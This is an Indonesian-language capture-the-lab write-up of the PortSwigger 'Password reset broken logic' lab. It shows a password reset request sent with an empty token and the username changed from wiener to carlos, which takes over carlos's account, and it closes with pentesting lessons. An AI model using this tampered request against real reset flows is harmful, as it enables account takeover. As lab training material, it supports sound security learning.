# PortSwigger Web Security Academy

# Lab Write-up

## Password reset broken logic

-   **Category:** Authentication Vulnerabilities → Vulnerabilities in
    other authentication mechanisms
-   **Difficulty:** Apprentice
-   **Status:** ✅ Solved

------------------------------------------------------------------------

# Objective

-   Mengeksploitasi kelemahan pada mekanisme password reset.
-   Menemukan cara mengubah password tanpa validasi reset token yang
    benar.
-   Mengubah password akun `carlos`.
-   Login sebagai `carlos` dan mengakses halaman **My account**.

------------------------------------------------------------------------

# Konsep

Password reset yang aman harus memastikan bahwa **reset token**
benar-benar valid dan terikat dengan akun yang meminta perubahan
password.

Pada lab ini, aplikasi memiliki kelemahan pada proses password reset:

1.  Reset token diberikan melalui parameter
    `temp-forgot-password-token`.
2.  Saat password baru dikirim, server tidak benar-benar memvalidasi
    nilai token tersebut.
3.  Request password reset juga mengandung parameter `username`.
4.  Parameter `username` dapat dimodifikasi dari `wiener` menjadi
    `carlos`.
5.  Akibatnya, attacker dapat mengubah password akun lain tanpa memiliki
    reset token yang valid untuk akun tersebut.

Secara sederhana:

``` text
Normal flow:

Password Reset
      ↓
Valid Reset Token
      ↓
Identify User
      ↓
Change Password
```

Pada aplikasi yang vulnerable:

``` text
Password Reset
      ↓
Token tidak divalidasi dengan benar
      ↓
Username dapat dimanipulasi
      ↓
Change Password untuk target
      ↓
Account Takeover
```

------------------------------------------------------------------------

# Tools

-   Burp Suite
-   Proxy
-   HTTP History
-   Repeater
-   Web browser

------------------------------------------------------------------------

# Credentials

``` text
Username: wiener
Password: peter
Victim: carlos
```

------------------------------------------------------------------------

# Langkah Penyelesaian

## 1. Akses Password Reset

Login ke aplikasi menggunakan credential yang diberikan:

``` text
wiener:peter
```

Kemudian pilih:

``` text
Forgot your password?
```

Masukkan username:

``` text
wiener
```

------------------------------------------------------------------------

## 2. Amati Password Reset Request

Buka:

``` text
Burp Suite
→ Proxy
→ HTTP History
```

Cari request password reset.

Request kemudian dikirim ke **Burp Repeater** untuk dianalisis dan
dimodifikasi.

Contoh struktur request:

``` http
POST /forgot-password?temp-forgot-password-token=...
```

Request body berisi beberapa parameter, termasuk:

``` text
temp-forgot-password-token=...
username=wiener
new-password-1=...
new-password-2=...
```

Hal penting yang perlu diperhatikan adalah adanya dua parameter yang
berkaitan dengan reset token:

``` text
temp-forgot-password-token
```

dan identitas user:

``` text
username
```

------------------------------------------------------------------------

## 3. Uji Validasi Reset Token

Di Burp Repeater, hapus nilai dari parameter:

``` text
temp-forgot-password-token
```

Lakukan pengujian pada parameter tersebut di URL dan request body.

Contoh:

``` http
POST /forgot-password?temp-forgot-password-token=
```

Body:

``` text
temp-forgot-password-token=&username=wiener&new-password-1=pass1&new-password-2=pass1
```

Request tetap diproses oleh aplikasi.

Ini menunjukkan bahwa aplikasi tidak melakukan validasi reset token
sebagaimana mestinya.

### Temuan

> **Reset token tidak wajib divalidasi ketika password baru dikirim.**

Ini merupakan inti dari **broken password reset logic** pada lab.

------------------------------------------------------------------------

## 4. Uji Manipulasi Username

Setelah mengetahui bahwa reset token tidak divalidasi dengan benar, uji
parameter:

``` text
username
```

Ubah:

``` text
username=wiener
```

menjadi:

``` text
username=carlos
```

Tetap gunakan password baru yang kita tentukan.

Contoh:

``` text
temp-forgot-password-token=&username=carlos&new-password-1=pass1&new-password-2=pass1
```

Kirim request melalui **Burp Repeater**.

------------------------------------------------------------------------

## 5. Login sebagai Carlos

Kembali ke browser.

Login menggunakan:

``` text
Username: carlos
Password: pass1
```

Jika berhasil login, buka:

``` text
My account
```

Akun yang tampil menunjukkan:

``` text
Your username is: carlos
```

Lab kemudian dinyatakan selesai.

------------------------------------------------------------------------

# Evidence

Screenshot yang digunakan selama pengujian:

1.  Menemukan request `POST /forgot-password` dan mengirimnya ke
    Repeater.
2.  Memodifikasi parameter `username` dan password.
3.  Login sebagai `carlos` dan mendapatkan status **Lab Solved**.

> Simpan screenshot tersebut di folder repository yang sama jika ingin
> menampilkannya sebagai evidence pada GitHub.

Contoh struktur:

``` text
Authentication/
├── Password-reset-broken-logic.md
└── images/
    ├── 01-find-forgot-password-request.png
    ├── 02-change-username-and-password.png
    └── 03-lab-solved.png
```

------------------------------------------------------------------------

# Hal yang Dipelajari

-   Password Reset Logic
-   Broken Authentication Logic
-   Reset Token Validation
-   Parameter Tampering
-   Username Manipulation
-   Account Takeover
-   Burp Proxy
-   Burp HTTP History
-   Burp Repeater
-   HTTP Request Analysis
-   Authentication Testing

------------------------------------------------------------------------

# Kendala yang Ditemui

-   Awalnya fokus pada reset token karena token diberikan melalui URL.
-   Setelah request dikirim ke Repeater, perlu membandingkan behaviour
    ketika token dihapus.
-   Setelah diketahui token tidak divalidasi, parameter `username`
    menjadi titik penting untuk diuji.
-   Perubahan username dari `wiener` menjadi `carlos` memungkinkan
    password akun target diubah.

------------------------------------------------------------------------

# Insight

Password reset merupakan bagian penting dari authentication dan harus
diperlakukan sebagai **authentication boundary**.

Jangan hanya menguji login. Mekanisme seperti:

``` text
Forgot Password
Password Reset
Account Recovery
Email Verification
```

juga harus diuji.

Dalam lab ini, kelemahannya bukan pada password itu sendiri, tetapi pada
**logic yang menentukan siapa yang berhak melakukan perubahan
password**.

Hal yang perlu selalu diperiksa saat melakukan penetration testing:

``` text
1. Apa yang menentukan identitas user?
2. Apa yang membuktikan user berhak melakukan tindakan?
3. Apakah token benar-benar divalidasi?
4. Apakah parameter user dapat dimanipulasi?
5. Apakah server mempercayai parameter dari client?
```

Jika mekanisme authorization pada password reset rusak, dampaknya dapat
menjadi:

``` text
Broken Password Reset
        ↓
Password Change
        ↓
Account Takeover
```

------------------------------------------------------------------------

# Checklist

-   [x] Access password reset functionality
-   [x] Capture password reset request
-   [x] Send request to Burp Repeater
-   [x] Identify `temp-forgot-password-token`
-   [x] Test password reset without a valid token
-   [x] Identify username parameter
-   [x] Modify username to `carlos`
-   [x] Set a new password
-   [x] Login as `carlos`
-   [x] Access My account
-   [x] Lab Solved

------------------------------------------------------------------------

# Result

**Lab:** Password reset broken logic

**Status:** ✅ Solved

**Impact:** Account takeover through broken password reset logic.

**Primary Technique:** Parameter Tampering + Missing Reset Token
Validation
